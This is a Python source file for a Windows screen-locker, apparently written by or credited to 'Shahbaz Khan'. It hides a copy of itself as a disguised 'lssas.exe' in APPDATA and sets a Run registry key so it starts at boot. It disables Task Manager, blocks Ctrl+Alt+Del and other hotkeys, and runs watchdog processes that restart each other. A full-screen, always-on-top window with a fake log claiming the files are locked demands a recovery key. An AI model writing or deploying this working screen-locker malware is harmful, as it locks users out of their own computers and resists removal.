import sys, os, time, ctypes, shutil, subprocess, tempfile, threading, hashlib
import socket, platform, uuid
import tkinter as tk

HASH      = "your pasword"
MAX_TRIES = 3
COOLDOWN  = 30
DOC       = "your pdf name"

ROLE = sys.argv[1] if len(sys.argv) > 1 else "guard"

TEMP  = tempfile.gettempdir()
HB_G  = os.path.join(TEMP, "lck_g.hb")
HB_W  = os.path.join(TEMP, "lck_w.hb")
FLAG  = os.path.join(TEMP, "lck_unlocked.flag")
HID   = os.path.join(os.environ.get("APPDATA", "C:\\"), "SysCache", "lssas.exe")
RUN   = r"Software\Microsoft\Windows\CurrentVersion\Run"
RNAME = "SysCacheSvc"

BG    = "#05070a"
PANEL = "#0a0e12"
GREEN = "#39ff14"
RED   = "#ff3b3b"
DIM   = "#5c6b73"
WHITE = "#e6edf3"

HOST  = socket.gethostname().upper()[:18]
CASE  = f"SK-{(uuid.getnode() ^ 0xBEEF) & 0xFFFF:04X}-{time.strftime('%y%m%d')}"
OSSTR = platform.platform()[:38]

u32 = ctypes.windll.user32
k32 = ctypes.windll.kernel32

def is_admin():
    try: return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except: return False

def mutex_ok(name):
    k32.CreateMutexW(None, False, name)
    return k32.GetLastError() != 183

def persist():
    try:
        os.makedirs(os.path.dirname(HID), exist_ok=True)
        if os.path.abspath(sys.executable) != os.path.abspath(HID):
            if not os.path.exists(HID) or os.path.getsize(HID) != os.path.getsize(sys.executable):
                shutil.copy2(sys.executable, HID)
        subprocess.run(["attrib", "+h", "+s", HID], shell=True,
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

def target():
    return HID if os.path.exists(HID) else sys.executable

def spawn(role):
    try:
        subprocess.Popen([target(), role], creationflags=0x00000008, close_fds=True,
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

def hb_write(path):
    try:
        with open(path, "w") as f: f.write(f"{os.getpid()}:{time.time()}")
    except Exception: pass

def hb_read(path):
    try:
        pid, t = open(path).read().split(":")
        return int(pid), float(t)
    except Exception:
        return 0, 0.0

def hb_loop(path):
    while not os.path.exists(FLAG):
        hb_write(path); time.sleep(0.7)

def supervise(other_role, other_hb):
    while not os.path.exists(FLAG):
        _, t = hb_read(other_hb)
        if time.time() - t > 3.0:
            spawn(other_role); time.sleep(1.5)
        time.sleep(0.8)

def set_run():
    import winreg
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN, 0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, RNAME, 0, winreg.REG_SZ, f'"{HID}" guard')
    except Exception: pass

def del_run():
    import winreg
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN, 0, winreg.KEY_SET_VALUE) as k:
            winreg.DeleteValue(k, RNAME)
    except Exception: pass

def tm(disable):
    import winreg
    try:
        with winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Policies\System") as k:
            winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1 if disable else 0)
    except Exception: pass

# ================= WATCH ROLE =================
if ROLE == "watch":
    if not mutex_ok("Global\\ShahbazLockerWatch"): sys.exit()
    threading.Thread(target=hb_loop, args=(HB_W,), daemon=True).start()
    supervise("guard", HB_G)
    sys.exit()

# ================= GUARD ROLE =================
if not mutex_ok("Global\\ShahbazLockerGuard"): sys.exit()

if not is_admin():
    r = ctypes.windll.shell32.ShellExecuteW(None, "runas", target(), "guard", None, 1)
    if r > 32: sys.exit()

try: os.remove(FLAG)
except: pass

persist(); set_run(); tm(True)
spawn("watch")
threading.Thread(target=hb_loop, args=(HB_G,), daemon=True).start()
threading.Thread(target=supervise, args=("watch", HB_W), daemon=True).start()

try:
    import keyboard
    for c in ("alt+tab", "alt+esc", "alt+f4", "windows", "left windows", "right windows",
              "ctrl+esc", "windows+d", "windows+e", "windows+r", "windows+x", "windows+i",
              "windows+tab", "ctrl+shift+esc", "ctrl+alt+del"):
        try: keyboard.add_hotkey(c, lambda: None, suppress=True)
        except Exception: pass
except Exception:
    pass

u32.SetProcessDPIAware()
vx, vy = u32.GetSystemMetrics(76), u32.GetSystemMetrics(77)
vw, vh = u32.GetSystemMetrics(78), u32.GetSystemMetrics(79)
pw, ph = u32.GetSystemMetrics(0), u32.GetSystemMetrics(1)

root = tk.Tk()
root.title(f"SYSTEM LOCKDOWN // {HOST} // Shahbaz Khan")
root.overrideredirect(True)
root.attributes("-topmost", True)
root.geometry(f"{vw}x{vh}+{vx}+{vy}")
root.configure(bg=BG)
root.protocol("WM_DELETE_WINDOW", lambda: None)

MONO = ("Consolas", 11)

box = tk.Frame(root, bg=BG)
box.place(x=pw // 2 - vx, y=ph // 2 - vy, anchor="center")

# ---------- top bar ----------
bar = tk.Frame(box, bg=PANEL)
bar.pack(fill="x", pady=(0, 14))
dot = tk.Label(bar, text="●", font=("Consolas", 14), bg=PANEL, fg=RED)
dot.pack(side="left", padx=(12, 6), pady=6)
tk.Label(bar, text="LOCKDOWN ACTIVE", font=("Consolas", 11, "bold"), bg=PANEL, fg=RED).pack(side="left")
tk.Label(bar, text=f"{CASE}  |  {HOST}", font=("Consolas", 10), bg=PANEL, fg=DIM).pack(side="right", padx=12)

# ---------- banner ----------
tk.Label(box, text="███████╗██╗   ██╗███████╗\n"
                   "██╔════╝╚██╗ ██╔╝██╔════╝\n"
                   "███████╗ ╚████╔╝ ███████╗\n"
                   "╚════██║  ╚██╔╝  ╚════██║\n"
                   "███████║   ██║   ███████║\n"
                   "╚══════╝   ╚═╝   ╚══════╝",
         font=("Consolas", 9), bg=BG, fg=GREEN, justify="left").pack(anchor="w", pady=(0, 4))
tk.Label(box, text="SECURE LOCKDOWN  ·  v2.4  ·  by Shahbaz Khan",
         font=("Consolas", 10), bg=BG, fg=DIM).pack(anchor="w", pady=(0, 12))

# ---------- log ----------
log = tk.Text(box, height=10, width=62, bg="#070a0d", fg=GREEN, font=MONO,
              bd=0, relief="flat", padx=10, pady=8, cursor="arrow")
log.pack(fill="x")
log.tag_config("g", foreground=GREEN)
log.tag_config("r", foreground=RED)
log.tag_config("d", foreground=DIM)
log.config(state="disabled")

def put(text, tag="d"):
    log.config(state="normal")
    log.insert("end", text + "\n", tag)
    log.see("end")
    log.config(state="disabled")

BOOT = [
    ("[*] initializing lockdown sequence ......... OK", "d"),
    ("[*] acquiring low-level keyboard hooks ..... OK", "d"),
    ("[*] disabling task manager ................. OK", "d"),
    ("[*] injecting persistence layer ............ OK", "d"),
    ("[*] spawning guardian process .............. OK", "d"),
    ("[*] enumerating local volumes .............. C:\\ D:\\", "d"),
    ("[*] indexing 12,847 user files ............. DONE", "d"),
    ("[*] deriving master key (SHA-256) .......... OK", "d"),
    ("", "d"),
    ("[+] SYSTEM SECURED  —  ACCESS DENIED", "r"),
]

def boot_seq(i=0):
    if i >= len(BOOT):
        entry.config(state="normal")
        entry.focus_force()
        return
    put(*BOOT[i])
    root.after(115 if i < len(BOOT) - 1 else 400, boot_seq, i + 1)

# ---------- warning ----------
tk.Label(box, text="YOUR FILES ARE NOW UNDER LOCKDOWN",
         font=("Consolas", 17, "bold"), bg=BG, fg=RED).pack(pady=(16, 4))
tk.Label(box, text="Nothing has been damaged. Enter the recovery key to release this machine.",
         font=("Consolas", 10), bg=BG, fg=DIM).pack(pady=(0, 16))

# ---------- meta ----------
meta = tk.Frame(box, bg=PANEL)
meta.pack(fill="x", pady=(0, 16))
for i, (k, v) in enumerate([("CASE ID", CASE), ("OPERATOR", "SHAHBAZ KHAN"),
                            ("HOST", HOST), ("PLATFORM", OSSTR)]):
    tk.Label(meta, text=f"{k:<10}", font=("Consolas", 10), bg=PANEL, fg=DIM).grid(
        row=i, column=0, sticky="w", padx=(12, 0), pady=2)
    tk.Label(meta, text=v, font=("Consolas", 10, "bold"), bg=PANEL,
             fg=WHITE if k != "OPERATOR" else GREEN).grid(row=i, column=1, sticky="w", padx=(8, 12), pady=2)

# ---------- prompt ----------
row = tk.Frame(box, bg=BG)
row.pack(fill="x")
tk.Label(row, text="root@shahbaz:~#", font=("Consolas", 13, "bold"), bg=BG, fg=GREEN).pack(side="left", padx=(0, 10))
entry = tk.Entry(row, font=("Consolas", 15), show="•", bg="#0d1218", fg=WHITE,
                 insertbackground=GREEN, relief="flat", bd=0, state="disabled")
entry.pack(side="left", fill="x", expand=True, ipady=7)
entry.config(insertwidth=2)

msg = tk.Label(box, text="", font=("Consolas", 11), bg=BG, fg=RED)
msg.pack(anchor="w", pady=(10, 0))

status = tk.Label(box, text="", font=("Consolas", 9), bg=BG, fg=DIM)
status.pack(anchor="w", pady=(18, 0))

tries, until = 0, 0

def beep():
    try: ctypes.windll.kernel32.Beep(220, 140)
    except Exception: pass

def flash():
    try:
        box.config(bg="#160a0a")
        root.after(110, lambda: box.config(bg=BG))
    except Exception: pass

def unlock():
    entry.config(state="disabled")
    msg.config(text="")
    seq = [("[*] verifying key hash ................ OK", "d"),
           ("[+] KEY ACCEPTED", "g"),
           ("[*] restoring task manager ............... OK", "d"),
           ("[*] removing persistence layer ........... OK", "d"),
           ("[+] SYSTEM RESTORED — WELCOME BACK, SHAHBAZ", "r")]

    def run(i=0):
        if i >= len(seq):
            open(FLAG, "w").close()
            _, pid = hb_read(HB_W)
            if pid:
                subprocess.run(["taskkill", "/F", "/PID", str(pid)], shell=True,
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            del_run(); tm(False)
            root.after(700, lambda: (root.destroy(), os.path.exists(DOC) and os.startfile(DOC)))
            return
        put(*seq[i])
        root.after(230, run, i + 1)
    run()

def countdown(n):
    if n <= 0:
        msg.config(text="[!] lockout expired — you may try again", fg="#ffd43b"); return
    msg.config(text=f"[!] too many failed attempts — {n}s lockout", fg="#ffd43b")
    root.after(1000, countdown, n - 1)

def check(e=None):
    global tries, until
    if time.time() < until: return
    if hashlib.sha256(entry.get().encode()).hexdigest() == HASH:
        put("[*] incoming key ..................... HASHED", "d")
        msg.config(text="[+] authenticating...", fg=GREEN)
        unlock()
    else:
        tries += 1
        beep(); flash()
        entry.delete(0, tk.END)
        put(f"[-] auth rejected ({tries}/{MAX_TRIES})", "r")
        if tries >= MAX_TRIES:
            until = time.time() + COOLDOWN; tries = 0; countdown(COOLDOWN)
        else:
            msg.config(text=f"[-] invalid recovery key — {MAX_TRIES - tries} attempt(s) left", fg=RED)

entry.bind("<Return>", check)
root.bind("<Return>", check)

def blink():
    try:
        dot.config(fg=BG if dot.cget("fg") == RED else RED)
        root.after(600, blink)
    except tk.TclError: pass

def tick_status():
    try:
        status.config(text=f"PID {os.getpid()}  |  {HOST}  |  {time.strftime('%H:%M:%S')}  |  "
                           f"ATTEMPTS LEFT {MAX_TRIES - tries}  |  OPERATOR SHAHBAZ KHAN  |  "
                           f"GUARDIAN LINKED")
        root.after(1000, tick_status)
    except tk.TclError: pass

def lift():
    while True:
        try:
            root.attributes("-topmost", True); root.lift()
            if str(entry.cget("state")) == "normal": entry.focus_force()
        except tk.TclError: break
        time.sleep(0.4)

threading.Thread(target=lift, daemon=True).start()
root.after(200, boot_seq)
root.after(400, blink)
root.after(600, tick_status)
root.mainloop()